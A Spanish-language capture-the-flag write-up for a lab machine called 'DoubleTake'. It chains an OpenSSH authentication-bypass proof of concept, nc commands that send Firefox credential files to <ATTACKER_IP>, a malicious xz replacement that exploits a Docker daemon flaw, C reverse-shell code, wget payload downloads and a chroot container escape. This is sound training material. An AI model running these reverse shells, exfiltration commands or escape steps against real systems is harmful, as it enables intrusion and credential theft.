# DoubleTake

**Dificultad**: Media

### Reconocimiento

La máquina objetivo fue `<TARGET_IP>`. El escaneo de servicios mostró dos puertos abiertos: SSH en el puerto 22 (`OpenSSH 10.6`) y HTTP en el puerto 80 (`nginx 1.24.0` en Ubuntu).

```
nmap -sVC -p22,80 -oN nmap/targeted <TARGET_IP>
```

El servidor web respondía `401 Unauthorized` y anunciaba el realm de autenticación básica `Zentara`. Se revisaron las tecnologías detectadas con herramientas de reconocimiento web y se hizo fuzzing de rutas, pero no aparecieron endpoints interesantes. El escaneo HTTP adicional tampoco encontró rutas y mostró que se permitían los métodos `GET`, `OPTIONS` y `HEAD`.

```
nmap -p80 --script http-enum,http-headers,http-methods,http-title,http-robots.txt -oN nmap/webScan <TARGET_IP>
```

También hice una comprobación manual de la respuesta HTTP:

```bash
curl -i http://<TARGET_IP>/
```

Para recibir los ficheros del perfil desde la máquina usé `nc` como listener y guardé cada transferencia en un archivo. Por ejemplo:

```bash
nc -lvnp 4444 > logins.json
```

Desde la máquina remota, los ficheros del perfil se enviaban al listener:

```sh
nc <ATTACKER_IP> 4444 < logins.json
nc <ATTACKER_IP> 4444 < key4.db
```

Al no encontrar una vía clara en la web, investigué las versiones detectadas por Nmap. La vulnerabilidad relevante era **CVE-2026-123158**, conocida como **SSHole**, un bypass de autenticación por contraseña de alta severidad (CVSS 3.1: 8.1) que afecta a OpenSSH anterior a 10.6p2 en Linux con musl libc y sin PAM, como Alpine Linux. En las versiones afectadas, un error en el manejo de la autenticación por contraseña puede provocar que el servidor acepte una contraseña que no es válida, permitiendo autenticarse como un usuario existente sin conocer su contraseña. No es una vulnerabilidad de “poner 300 caracteres” por sí sola: el PoC prueba primero una contraseña incorrecta y luego una cadena larga de `A` (300 por defecto), secuencia que desencadena el fallo en el entorno vulnerable.

El PoC conservado en `exploits/Attack-CVE-2026-123158.py` implementa esa secuencia. Probé varios nombres de usuario habituales y finalmente inicié sesión por SSH como `alpine`:

```
python3 exploits/Attack-CVE-2026-123158.py <TARGET_IP> 22 alpine
ssh alpine@<TARGET_IP>
```

Una vez dentro, los comandos de enumeración incluyeron:

```sh
id
uname -a
which xz
ls -la /usr/bin/xz
cat /etc/passwd
```

Ya dentro, inspeccioné el sistema, las rutas y las capabilities, sin encontrar una escalada local evidente. Durante la enumeración encontré datos de una cuenta/perfil de Mozilla Firefox y descargué los ficheros del perfil a `content/`.

Los valores etiquetados como `encryptedUsername` y `encryptedPassword` parecían cifrados, pero en este caso eran simplemente Base64. La entrada estaba asociada al host interno `172.17.0.1`:

```
Ym9i                                      -> bob
Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==      -> CorrectHorseBatteryStaple
```

El perfil también incluía `key4.db`, `cert9.db`, `pkcs11.txt` y `prefs.js`. Utilidades como `firepwd.py` permiten recuperar credenciales de perfiles Firefox cuando se dispone de los ficheros NSS necesarios; en esta captura, la herramienta validó la contraseña maestra (`password check? True`), pero indicó que no había contraseñas guardadas que descifrar. Para esta entrada concreta bastó decodificar los campos de `logins.json`.

La decodificación se puede reproducir desde la terminal:

```bash
echo 'Ym9i' | base64 -d
echo 'Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==' | base64 -d
python firepwd.py -d zentara.default
```

El último comando sirve para verificar/procesar el perfil Firefox; en este caso no mostró logins descifrables porque los valores recuperados ya eran Base64 simple.

### Explotación

El perfil permitió recuperar las credenciales `bob:CorrectHorseBatteryStaple`. Las utilicé en la página web protegida por autenticación básica. Tras acceder apareció un chatbot de funcionalidad limitada, con un registro de conversaciones. Una sección relacionada con contenedores mostraba información sobre Docker y su versión, lo que dio pie a investigar vulnerabilidades aplicables a esa versión.

Desde la interfaz web autenticada como `bob` también se podían subir archivos TAR o formatos comprimidos similares. La aplicación los extraía en el contenedor y permitía indicar rutas de destino arbitrarias. Los archivos extraídos quedaban con permisos completos y como propietario `root`, por lo que la funcionalidad ofrecía una primitiva potente para sobrescribir ficheros.

Por separado, probé las credenciales recuperadas por SSH. Tras un primer intento fallido y una nueva conexión, obtuve una sesión como `bob` en un sistema Alpine:

```
ssh bob@<TARGET_IP>
```

También revisé procesos e información del usuario con los comandos disponibles:

```sh
ps aux
id
sudo -l
```

Como los archivos subidos quedaban propiedad de `root`, también consideré reemplazar un ejecutable que se ejecutara periódicamente con privilegios root por un binario propio. No encontré un candidato al revisar los procesos con `ps aux`, y no logré ejecutar `pspy`; probablemente influyó lo reducido del entorno Alpine y las herramientas disponibles.

Otra idea fue modificar `/etc/passwd`: añadir un usuario con UID 0 o cambiar la contraseña de `root` por una conocida. Sin embargo, el entorno era muy limitado. No conseguí usar `sudo` ni `su`, y tampoco pude iniciar sesión como `root` por SSH, así que no logré convertir esos cambios en una sesión interactiva. Finalmente aproveché la sobrescritura para sustituir `xz` y activar la vulnerabilidad del daemon Docker al procesar un archivo comprimido.

En la máquina atacante preparé el binario de la shell inversa a partir del código de `exploits/xz.c` y abrí el listener correspondiente:

```bash
gcc exploits/xz.c -o exploits/xz
nc -lvnp 334
```

En la petición de despliegue se indicaba el contenedor `zentara-alpine` y se adjuntaba el archivo TAR. La forma general registrada fue:

```bash
curl -i 'http://<TARGET_IP>/deploy' \\
	-F 'file=@xz.tar' \\
	-F 'container=zentara-alpine'
```

El núcleo de `xz.c` conecta el proceso al listener y redirige los tres descriptores estándar al socket antes de ejecutar la shell:

```c
connect(sockt, (struct sockaddr *)&revsockaddr, sizeof(revsockaddr));
dup2(sockt, 0);
dup2(sockt, 1);
dup2(sockt, 2);
execve("/bin/sh", argv, NULL);
```

### Escalada

La aplicación permitía desplegar archivos en el contenedor y mostraba Docker Engine **29.5.0**. Al investigar esta versión encontré **Docker Engine < 29.5.1 Arbitrary Code Execution**, identificada como **CVE-2026-41567**. Según la descripción del aviso, cuando se carga un archivo comprimido a un contenedor mediante `PUT /containers/{id}/archive` o `docker cp -`, una orden incorrecta de operaciones hace que el daemon resuelva herramientas de descompresión (por ejemplo, `xz` o `unpigz`) desde el sistema de archivos del contenedor en lugar del host. Si el contenedor contiene una de estas herramientas manipulada, al procesar un archivo comprimido puede ejecutarse código con los privilegios completos del daemon, incluido UID 0 del host y capabilities sin restricciones. La corrección indicada es actualizar Docker Engine a 29.5.1 o posterior.

Aproveché el despliegue para colocar una versión manipulada de `xz` en `/usr/bin/xz` dentro del contenedor. Después, al procesar un archivo comprimido `.xz`, el daemon utilizó el descompresor del contenedor debido al orden incorrecto de resolución y ejecución. La carga, cuyo código está en `exploits/xz.c`, conecta de vuelta a `<ATTACKER_IP>:334`, redirige entrada, salida y error al socket, y ejecuta `/bin/sh`. En el listener recibí una shell privilegiada.

Para transferir los binarios al contenedor serví el directorio de trabajo por HTTP y los descargué desde la shell remota. La transcripción registra este flujo:

```bash
# Atacante
python -m http.server 8000

# Máquina objetivo (ajustar la ruta/nombre según el archivo servido)
wget http://<ATTACKER_IP>:8000/xz
chmod u+x xz
```

En la shell recibida comprobé el contexto y los privilegios:

```sh
whoami
id
hostname
pwd
cat /root/root.txt
```

La carga de `xz.c` usa una dirección y puerto de callback definidos al compilarla; en el writeup se han sustituido por `<ATTACKER_IP>` para que sea reutilizable.

La shell inicial mostraba `whoami` como `root`, pero la evidencia del primer acceso reflejaba el entorno Alpine con las cuentas `alpine` y `bob`; por eso comprobé explícitamente si estaba en el host o en el contenedor. La vía de explotación de CVE-2026-41567 puede dar ejecución con los privilegios del daemon en el host; en esta sesión, la captura inicial no bastó para localizar `/root/root.txt`, así que continué con el cambio de raíz descrito a continuación.

Para acceder al sistema de archivos del host preparé `exploits/host.c`. El detalle esencial es montar `proc` antes de usar `/proc/1/root`; sin el montaje, esa ruta puede no estar disponible en el namespace del contenedor y el `chroot` no conduce al host. El helper monta `procfs`, ejecuta `chroot("/proc/1/root")`, cambia a `/` y abre una shell inversa a `<ATTACKER_IP>:4334`.

El fragmento que realiza el cambio de raíz es:

```c
mount("proc", "/proc", "proc", 0, NULL);
chroot("/proc/1/root");
chdir("/");
```

Compilé el helper de forma estática y preparé un listener para la segunda conexión:

```bash
gcc -static -o host exploits/host.c
nc -lvnp 4334
```

El helper se transfirió a `/tmp` y se ejecutó desde la shell:

```sh
cd /tmp
wget http://<ATTACKER_IP>:8000/host
chmod u+x host
./host
```

Compilé el helper estáticamente, lo transferí al entorno y lo ejecuté desde la shell privilegiada. Recibí la conexión en el puerto 4334 y comprobé el host con `uname -a`, que mostró el hostname `doubletake` y el kernel Ubuntu. Esta vez la sesión correspondía al host, no al contenedor.

Los comandos de comprobación final fueron:

```sh
uname -a
hostname
cat /root/root.txt
```

La transcripción disponible termina antes de leer la flag: confirma root en el host, pero no registra el contenido de `/root/root.txt`. Añade ese valor desde la shell del host para dejar documentado el último paso.
